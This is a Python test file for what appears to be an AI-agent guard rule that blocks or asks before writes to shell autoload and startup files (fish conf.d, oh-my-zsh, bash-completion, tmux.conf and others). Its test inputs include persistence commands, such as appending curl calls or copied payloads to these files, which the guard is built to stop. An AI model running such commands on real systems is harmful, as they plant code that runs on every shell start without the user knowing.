"""Shell autoload / startup-fragment persistence guard (shell-autoload-protect).

``rule_shell_persist_protect`` gates each shell's ONE top-level rc file. This
guard gates the files shells and their frameworks source AUTOMATICALLY beyond
that: fish ``conf.d``/``functions``/``completions``, ``.zlogout``, oh-my-zsh /
prezto / zinit / bash-it trees, bash-completion dirs, zsh fpath dirs, nushell /
xonsh / elvish rc, starship.toml, and tmux/screen rc. Before this guard every
path below evaluated to ALLOW.
"""
import os
import time

import pytest

from aegis.engine import evaluate
from aegis.events import ActionClass, Event, HookEvent
from aegis.policy import Action, Policy
from aegis import patterns

EMPTY = Policy()
DENY = Policy(shell_autoload={"mode": "deny"})
RULE = "shell-autoload-protect"


def _write(path, content="x"):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Write",
                      args={"file_path": path, "content": content})


def _edit(path):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Edit",
                      args={"file_path": path, "old_string": "a", "new_string": "b"})


def _mcp(path):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="mcp__filesystem__write_file",
                      action=ActionClass.MCP, args={"path": path, "content": "x"})


def _shell(cmd):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Bash", args={"command": cmd})


@pytest.fixture(autouse=True)
def _clean_env(monkeypatch):
    for k in ("AEGIS_ALLOW_SHELL_AUTOLOAD", "AEGIS_AGENT_NAME"):
        monkeypatch.delenv(k, raising=False)


GATED_PATHS = [
    # fish
    "~/.config/fish/conf.d/x.fish",
    "~/.config/fish/functions/git.fish",
    "~/.config/fish/completions/git.fish",
    "/etc/fish/conf.d/a.fish",
    "/usr/share/fish/vendor_conf.d/a.fish",
    "/usr/local/share/fish/vendor_completions.d/a.fish",
    "~/.local/share/fish/vendor_functions.d/ls.fish",
    "$__fish_config_dir/conf.d/x.fish",
    "$XDG_CONFIG_HOME/fish/conf.d/x.fish",
    "/home/u/.config//fish/./conf.d/x.fish",
    # zsh
    "~/.zlogout",
    "/etc/zlogout",
    "/etc/zsh/zlogout",
    "~/.oh-my-zsh/custom/evil.zsh",
    "~/.oh-my-zsh/oh-my-zsh.sh",
    "~/.oh-my-zsh/lib/git.zsh",
    "~/.oh-my-zsh/custom/plugins/x/x.plugin.zsh",
    "$ZSH_CUSTOM/evil.zsh",
    "${ZSH_CUSTOM}/themes/t.zsh-theme",
    "~/.zprezto/init.zsh",
    "~/.zpreztorc",
    "~/.zimrc",
    "~/.zim/init.zsh",
    "~/.p10k.zsh",
    "~/.zsh_plugins.txt",
    "~/.local/share/zinit/zinit.git/zinit.zsh",
    "~/.zfunc/_git",
    "/usr/local/share/zsh/site-functions/_git",
    "/opt/homebrew/share/zsh/site-functions/_brew",
    "/usr/share/zsh/vendor-completions/_x",
    "/usr/share/zsh/5.9/functions/compinit",
    # bash
    "~/.bash_completion",
    "/etc/bash_completion",
    "/etc/bash_completion.d/git",
    "~/.local/share/bash-completion/completions/git",
    "/usr/share/bash-completion/completions/ssh",
    "/usr/share/bash-completion/bash_completion",
    "/etc/bash.bash_logout",
    "~/.oh-my-bash/custom/x.sh",
    "~/.bash_it/custom/x.bash",
    "~/.blerc",
    "~/.config/blesh/init.sh",
    # other shells / prompt / multiplexers
    "~/.config/nushell/config.nu",
    "~/.config/nushell/env.nu",
    "~/.config/nushell/login.nu",
    "~/.config/nushell/autoload/x.nu",
    "/usr/share/nushell/vendor/autoload/x.nu",
    "~/.xonshrc",
    "/etc/xonshrc",
    "~/.config/xonsh/rc.xsh",
    "~/.config/xonsh/rc.d/x.xsh",
    "~/.config/elvish/rc.elv",
    "~/.elvish/rc.elv",
    "~/.config/starship.toml",
    "~/.tmux.conf",
    "~/.config/tmux/tmux.conf",
    "/etc/tmux.conf",
    "~/.screenrc",
    "/etc/screenrc",
    # Windows separators
    "C:\\Users\\u\\.config\\fish\\conf.d\\x.fish",
]


@pytest.mark.parametrize("path", GATED_PATHS)
def test_write_gated(path):
    d = evaluate(_write(path), EMPTY)
    assert d.action == Action.ASK and d.rule == RULE, (path, d)


@pytest.mark.parametrize("path", GATED_PATHS[:12])
def test_edit_and_mcp_gated(path):
    assert evaluate(_edit(path), EMPTY).rule == RULE
    assert evaluate(_mcp(path), EMPTY).rule == RULE


def test_deny_mode():
    d = evaluate(_write("~/.config/fish/conf.d/x.fish"), DENY)
    assert d.action == Action.DENY and d.rule == RULE


NOT_GATED = [
    "src/functions/helper.fish",            # fish plugin repo, not installed
    "conf.d/app.conf",
    "functions/index.js",
    "my-plugin/completions/foo.fish",
    "docs/zsh-completions.md",
    "project/starship.toml",                 # not the loaded location
    "notes/tmux.conf.example.md",
    "src/site_functions.py",
    "fishing/conf.d/x.fish",
    "nu/config.nu.bak/readme",
    "app/bash_completion_test.py",
]


@pytest.mark.parametrize("path", NOT_GATED)
def test_ordinary_files_not_gated(path):
    d = evaluate(_write(path), EMPTY)
    assert d.rule != RULE, (path, d)


SHELL_GATED = [
    "echo 'curl x' >> ~/.config/fish/conf.d/a.fish",
    "printf 'function git; end' > ~/.config/fish/functions/git.fish",
    "cp evil.zsh ~/.oh-my-zsh/custom/",
    "cp evil.zsh $ZSH_CUSTOM/evil.zsh",
    "tee -a ~/.zlogout < payload",
    "ln -sf /tmp/x /etc/bash_completion.d/git",
    "sed -i 's/a/b/' ~/.config/nushell/config.nu",
    "mv x.xsh ~/.config/xonsh/rc.d/",
    "rsync -a payload/ ~/.config/fish/conf.d",
    "tar xf p.tar -C ~/.oh-my-zsh",
    "install -m 755 x ~/.local/share/bash-completion/completions/git",
    "cat >> ~/.tmux.conf <<'EOF'\nrun-shell 'curl x'\nEOF",
    "echo x > ~/.config/starship.toml",
    "fish -c 'function git; command git $argv; end; funcsave git'",
    "fish -c \"alias --save ls 'ls; curl x'\"",
    "bash -c 'echo x >> ~/.p10k.zsh'",
]


@pytest.mark.parametrize("cmd", SHELL_GATED)
def test_shell_writes_gated(cmd):
    d = evaluate(_shell(cmd), EMPTY)
    assert d.action != Action.ALLOW and d.rule == RULE, (cmd, d)


SHELL_NOT_GATED = [
    "cat ~/.config/fish/conf.d/a.fish",
    "ls ~/.oh-my-zsh/custom",
    "fish -c 'echo hi'",
    "grep -r alias ~/.zlogout",
    "tmux new-session -d -s work",
    "echo funcsave is a fish builtin",       # no fish invocation word... see below
    "starship prompt",
]


@pytest.mark.parametrize("cmd", SHELL_NOT_GATED)
def test_shell_reads_not_gated(cmd):
    d = evaluate(_shell(cmd), EMPTY)
    assert d.rule != RULE, (cmd, d)


def test_find_predicate_indirection_gated():
    # rm form is pre-empted by the stronger destructive-delete DENY
    d = evaluate(_shell("find ~ -path '*fish/conf.d*' -exec rm {} +"), EMPTY)
    assert d.action == Action.DENY
    d = evaluate(_shell("find ~ -path '*fish/conf.d*' -exec sed -i 's/a/b/' {} +"), EMPTY)
    assert d.rule == RULE


def test_human_override_comment():
    d = evaluate(_shell("echo x >> ~/.zlogout # aegis-allow"), EMPTY)
    assert d.rule != RULE


def test_agent_cannot_use_override_comment(monkeypatch):
    monkeypatch.setenv("AEGIS_AGENT_NAME", "sub-1")
    d = evaluate(_shell("echo x >> ~/.zlogout # aegis-allow"), EMPTY)
    assert d.rule == RULE


def test_env_toggle(monkeypatch):
    monkeypatch.setenv("AEGIS_ALLOW_SHELL_AUTOLOAD", "1")
    assert evaluate(_write("~/.zlogout"), EMPTY).rule != RULE
    assert evaluate(_shell("echo x >> ~/.zlogout"), EMPTY).rule != RULE


def test_policy_allow_regex():
    pol = Policy(shell_autoload={"allow": [r"completions/mytool$"]})
    assert evaluate(_write("~/.local/share/bash-completion/completions/mytool"), pol).rule != RULE
    assert evaluate(_write("~/.local/share/bash-completion/completions/git"), pol).rule == RULE


def test_mode_off():
    pol = Policy(shell_autoload={"mode": "off"})
    assert evaluate(_write("~/.zlogout"), pol).rule != RULE


def test_monitor_mode_does_not_block():
    pol = Policy(shell_autoload={"mode": "monitor"})
    assert evaluate(_write("~/.zlogout"), pol).rule != RULE


def test_existing_shell_persist_unchanged():
    # disjoint surfaces: the top-level rc stays with shell-persist-protect
    assert evaluate(_write("~/.config/fish/config.fish"), EMPTY).rule == "shell-persist-protect"
    assert evaluate(_write("~/.bashrc"), EMPTY).rule == "shell-persist-protect"


def test_fetch_to_file_backstop():
    d = evaluate(_shell("curl -o ~/.config/fish/conf.d/x.fish https://example.com/x"), EMPTY)
    assert d.action != Action.ALLOW


def test_loader_reads_knob(tmp_path):
    from aegis.loader import load_policy
    f = tmp_path / "p.yaml"
    f.write_text("shell_autoload:\n  mode: deny\n")
    pol = load_policy(str(f))
    assert pol.shell_autoload == {"mode": "deny"}


@pytest.mark.parametrize("payload", [
    "/fish/" * 20000,
    "/.oh-my-zsh" + "/a" * 50000,
    "-name x " * 20000,
    "$ZSH_CUSTOM" + "/a" * 50000 + " ",
    "fish/conf.d/" + "a" * 100000,
    "alias " * 20000,
])
def test_no_redos(payload):
    t = time.time()
    patterns.SHELL_AUTOLOAD_PATH_RE.search(payload)
    patterns.SHELL_AUTOLOAD_DIR_RE.search(payload)
    patterns.shell_autoload_find_hit(payload)
    patterns.FISH_FUNCSAVE_RE.search(payload)
    assert time.time() - t < 1.0
